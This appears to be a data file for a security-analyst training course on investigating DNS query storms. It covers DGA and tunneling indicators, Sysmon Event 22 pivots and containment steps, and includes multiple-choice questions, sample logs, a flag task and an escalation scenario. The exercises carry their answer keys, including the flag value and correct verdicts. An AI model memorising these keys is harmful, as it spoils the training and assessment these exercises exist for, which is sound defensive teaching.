          "You receive an alert: \"NXDOMAIN Storm Detected, workstation WKSTN-DEV-044 queried 487 non-existent domains in the past 5 minutes.\" How do you investigate this efficiently and reach a verdict?\n\n**Step 1: Characterize the storm**\n\nCollect all the NXDOMAIN queries from the alerting machine in the time window:\n- How many unique domains were queried?\n- What is the structure of the domain names? (Random characters? Specific TLDs? Common length?)\n- What time interval separates queries? (Rapid-fire = DGA; slower, data-encoded = tunneling)\n- Are any domains on threat intelligence feeds?\n\nIf the domains look like random strings (xj4k9m2n.com, p8a3c7f1.net, q2r6b4z0.org), this is a strong DGA indicator. If the domains all share the same base domain with long encoded subdomains (abc123def456.exfil.attacker.com), this looks more like DNS tunneling.\n\n**Step 2: Identify the responsible process using Sysmon**\n\nNetwork-level DNS logs tell you the machine's IP but not the specific process. Pivot to Sysmon Event 22 logs for the same machine at the same timestamps:\n- Filter: `event.code: \"22\" AND winlog.computer_name: \"WKSTN-DEV-044\"`\n- Look at `winlog.event_data.Image`: which executable is generating the DNS queries?\n\nRed flags for the Image field:\n- Unexpected location: C:\\Users\\[username]\\AppData\\Roaming\\ or C:\\Temp\\ instead of C:\\Windows\\ or C:\\Program Files\\\n- Masquerading as a legitimate process but in the wrong location: C:\\Users\\bob\\svchost.exe (svchost.exe should only live in C:\\Windows\\System32\\)\n- Unknown executable name with suspicious characteristics\n\n**Step 3: Correlate with other telemetry**\n\nDNS investigation does not happen in isolation. Pivot to:\n- **EDR/Sysmon process creation logs** (Event ID 1): how was the suspicious process launched? What is its parent process? What command line was used?\n- **Firewall logs**: did any connection attempts follow the successful DNS resolution (if any domains resolved)? Did the firewall block them?\n- **AV/EDR**: has the endpoint security solution already flagged this process or file?\n\n**Step 4: Domain analysis**\n\nFor any domains that resolved (NOERROR), investigate the domain:\n- Check VirusTotal for the domain name\n- Check domain registration date (WHOIS): newly registered domains (hours or days old) are more suspicious than established domains\n- Check domain reputation on URLScan.io. What does the website show?\n- Look up the IP addresses the domain resolves to. Are they on threat feeds?\n\n**When the signals conflict**\n\nSometimes the evidence pulls both ways: for example, heavy traffic from a process nobody can explain, but a domain that resolves and is not newly registered, and a host where EDR has flagged nothing. An established domain is not proof of safety, and a clean EDR result only means nothing has been flagged on the host so far, so do not force a verdict. Pass the case to the next tier with what you checked and what is still open, such as the process's command line and parent, and the query types and label lengths across all the traffic.\n\n**Step 5: Scope the infection**\n\nIf one machine has DGA activity, how many others do?\n- Search your DNS logs for queries to the same DGA domains from other machines\n- Search for the same binary hash (from EDR) across your fleet\n- Check if the malware is a known family, if so, look for its known persistence mechanisms, other malware it drops, and known C2 infrastructure\n\n**Step 6: Contain and eradicate**\n\nFor confirmed DGA malware:\n1. Isolate the affected workstation(s) immediately\n2. Add the successfully-resolved malicious domains and IPs to your DNS sinkhole and firewall blocklist\n3. Run full forensic acquisition of the infected system\n4. Search for the malware binary hash across all endpoints using EDR\n5. Identify initial infection vector (check email for phishing, check web proxy for drive-by download, check USB activity)\n6. Eradicate: remove persistence mechanisms, remove malware binary, patch the vulnerability that allowed infection\n7. Recover: restore from clean backup or reimage the machine\n\n**Key metrics for DNS monitoring**\n\nA mature DNS monitoring program tracks:\n- NXDOMAIN rate per host (baseline and alerts on spikes)\n- Domains per host per hour (baseline and alert on spikes)\n- Queries to newly registered domains (less than 30 days old)\n- Queries matching threat intelligence feeds (immediate high-priority alert)\n- Direct queries to external DNS resolvers bypassing your corporate resolver (8.8.8.8, 1.1.1.1 from workstations is suspicious. Malware does this to bypass your DNS monitoring and sinkholes)",
      },

      // ── Question 2 ──
      {
        type: "question",
        id: "dns-q2",
        question:
          "Sysmon Event ID 22 shows process C:\\Users\\frank\\AppData\\Roaming\\RuntimeBroker.exe making hundreds of DNS queries. RuntimeBroker.exe is the name of a standard Windows process. What technique does this most likely represent?",
        options: [
          "A per-user app in AppData that ships its own helper with the same name",
          "A Windows servicing change that relocated the binary into the profile",
          "Masquerading: malware running under the name of a trusted program",
          "Typosquatting: a lookalike name chosen to fool people into trusting it",
        ],
        answer: 2,
        explanation:
          "A Windows system binary name running from a user's AppData folder is the masquerading red flag the workflow teaches: the real RuntimeBroker.exe lives in C:\\Windows\\System32\\, the name is chosen to blend into process lists, and the location gives it away. Per-user apps do install into AppData, but they use their own names, not the name of a core Windows process. Windows servicing replaces system binaries inside C:\\Windows, it does not move them into a user profile. Typosquatting is about registered domain names that look almost like trusted ones: nothing here is a domain, and the file name is spelled exactly right.",
        xp: 20,
      },

      // ── Log Analysis ──
      {
        type: "log_analysis",
        id: "dns-la1",
        heading: "Sysmon Event 22: DGA DNS Storm Investigation",
        context:
          "Your SIEM has triggered a 'DGA Behavior Detected' alert for workstation WKSTN-HR-033 (owner sarah.okafor, Human Resources).\n\n**What the SIEM's 5-minute correlation tells you:** 247 Sysmon Event ID 22 queries from the same process, to 247 unique domains, 247 of them answered NXDOMAIN, about one every 1.2 seconds; sample names a7xk9m2j4q8b3n1r.cc, p3m1q9z4k7x2b6n8.cc, r8b2n4x7m1q3k9a5.cc.\n\n**What the log itself tells you:** the record below is one of those Event 22 entries, as Sysmon wrote it. Examine the process path, query name, and query result carefully (Sysmon records a non-existent domain as QueryStatus 9003 with QueryResults \"-\", a dash for no answer).",
        event: {
          id: "evt-dns-dga-001",
          ts: "2026-06-24T11:22:17.438Z",
          source: "dns",
          event_type: "dns_query",
          hostname: "WKSTN-HR-033",
          severity: "critical",
          vendor: "Microsoft Sysmon",
          raw: {
            "event.code": "22",
            "event.module": "sysmon",
            "event.provider": "Microsoft-Windows-Sysmon",
            "winlog.channel": "Microsoft-Windows-Sysmon/Operational",
            "winlog.computer_name": "WKSTN-HR-033.pemberton.example",
            "winlog.event_data.RuleName": "-",
            "winlog.event_data.UtcTime": "2026-06-24 11:22:17.438",
            "winlog.event_data.ProcessGuid": "{4d832f91-b2a1-4c77-0000-001027c86201}",
            "winlog.event_data.ProcessId": "7412",
            "winlog.event_data.QueryName": "a7xk9m2j4q8b3n1r.cc",
            "winlog.event_data.QueryStatus": "9003",
            "winlog.event_data.QueryResults": "-",
            "winlog.event_data.Image":
              "C:\\Users\\sarah.okafor\\AppData\\Local\\Temp\\WindowsUpdate\\svchost.exe",
            "winlog.event_data.User": "PEMBERTON\\sarah.okafor",
          },
        },
        questions: [
          {
            question:
              "What is the suspicious process making the DNS queries, and why is its location a major red flag?",
            options: [
              "svchost.exe in System32: it is odd for a service host to make this many DNS queries",
              "svchost.exe in the user's Temp folder: a system process name in a place it never runs from",
              "svchost.exe in Temp, but fine: the folder is named WindowsUpdate, so it is patch staging",
              "No process can be named: Sysmon Event 22 records the query but not the program",
            ],
            answer: 1,
            explanation:
              "The Image field is C:\\Users\\sarah.okafor\\AppData\\Local\\Temp\\WindowsUpdate\\svchost.exe. The real svchost.exe runs from C:\\Windows\\System32, never from a user's Temp folder, so this is a masquerade: the name blends into process lists and the path gives it away. Reading it as the System32 copy ignores the path actually logged. A folder called WindowsUpdate is just a name the attacker chose. Windows does not stage system binaries in a user's Temp directory. And naming the process is exactly what Event 22 adds over network DNS logs: the Image field.",
            xp: 25,
          },
          {
            question:
              "You now know which process is generating the storm. Which pivot best shows how that process got onto WKSTN-HR-033?",
            options: [
              "Resolver logs for the same .cc names queried by other hosts",
              "Sysmon Event ID 1 for ProcessId 7412: its parent and command line",
              "WHOIS on a7xk9m2j4q8b3n1r.cc to find out when it was registered",
              "Firewall logs for connections to the IP this query resolved to",
            ],
            answer: 1,
            explanation:
              "Event 22 records the query and the Image, but not who launched the process. Sysmon Event ID 1 (process creation) for the same ProcessId shows the parent and command line, which leads back to the dropper and the infection vector. Searching other hosts for the same names is the scoping step: valuable, but it answers “how far”, not “how it got here”. WHOIS on this name is a dead end: QueryStatus 9003 with QueryResults \"-\" (no answer) means it does not exist, so it is not registered. For the same reason there is no resolved IP to look for in the firewall logs.",
            xp: 25,
          },
        ],
      },

      // ── Flag ──
      {
        type: "flag",
        id: "dns-flag1",
        logTask: "dns-la1",
        prompt:
          "This is one of the Sysmon Event 22 entries from the DGA storm on WKSTN-HR-033. To count how many names failed across the whole window, you need the exact QueryStatus value Sysmon writes when a domain does not exist. Read it from this record and enter it.",
        answer: "9003",
        hint: "Look at the QueryName, then at QueryStatus and QueryResults together: a failed lookup has no answer in QueryResults.",
        xp: 35,
      },
      // ── Analyst Choice ──
      {
        type: "analyst_choice" as const,
        id: "dns-ac1",
        heading: "Verdict: 340 Queries to fastdelivery-cdn.com",
        scenario: "Your DNS monitoring tool flags WKSTN-DEV-019 for generating 340 DNS queries in 10 minutes to subdomains of 'fastdelivery-cdn.com'. Subdomains look like: 'a7x3k1q.fastdelivery-cdn.com', 'b9p4r2m.fastdelivery-cdn.com'. The domain is 8 months old and resolves correctly to Cloudflare IPs. The subdomain labels are 7 random alphanumeric characters each. No malware was detected by EDR on this host. What is your verdict?",
        event: {
          id: "evt-dns-ac-001",
          ts: "2026-06-25T14:32:07.000Z",
          source: "dns" as const,
          vendor: "Microsoft Sysmon",
          event_type: "dns_query" as const,
          severity: "medium" as const,
          hostname: "WKSTN-DEV-019",
          user_email: "t.okonkwo@pemberton.example",
          description: "High volume DNS queries to randomized subdomains: possible DGA or DNS tunneling",
          mitre_technique: "T1071.004",
          mitre_tactic: "Command and Control",
          raw: {
            "event.code": "22",
            "winlog.provider_name": "Microsoft-Windows-Sysmon",
            "winlog.channel": "Microsoft-Windows-Sysmon/Operational",
            "winlog.computer_name": "WKSTN-DEV-019.pemberton.example",
            "winlog.event_data.UtcTime": "2026-06-25 14:32:07.000",
            "winlog.event_data.ProcessGuid": "{9a1e3c57-0b2d-6670-2c04-000000003f00}",
            "winlog.event_data.ProcessId": "11284",
            "winlog.event_data.QueryName": "a7x3k1q.fastdelivery-cdn.com",
            "winlog.event_data.QueryStatus": "0",
            "winlog.event_data.QueryResults": "::ffff:104.21.47.82;::ffff:172.67.150.31;",
            "winlog.event_data.Image": "C:\\Users\\t.okonkwo\\AppData\\Local\\nvm\\v20.15.1\\node.exe",
            "winlog.event_data.User": "PEMBERTON\\t.okonkwo",
          },
        },
        correct_verdict: "escalate",
        explanation: "Escalation is correct: the evidence does not settle it either way. It is not the DGA pattern this room teaches: the names are subdomains of one domain that resolves (QueryStatus 0, an IP returned), not many unregistered domains failing with NXDOMAIN. It is also a weak fit for tunneling, whose labels are long and encoded, while these are only 7 characters. Against benign: 340 queries in 10 minutes to one domain is high volume, and the process is a node.exe from the user's nvm folder whose purpose you do not know, a developer tool, or a package doing something it should not. For benign: the domain is 8 months old and resolves to Cloudflare, and EDR flags nothing. A Tier-2 analyst should ask t.okonkwo what the project does, look at node.exe's command line and parent (Sysmon Event ID 1), compare the volume with other developers' machines, and check the query types and label lengths across all 340 queries.",
        fp_trap: "Random-looking labels are not proof of DGA or tunneling, and an 8-month-old domain on Cloudflare is real evidence on the benign side. But Cloudflare also fronts attacker domains, and “EDR found no malware” only means nothing has been flagged on the host so far. With an unexplained process generating heavy, unusual DNS, neither closing as benign nor declaring a true positive is supported yet. That gap is what escalation is for.",
        xp: 30,
      },

    ],
  },
];

export default rooms;
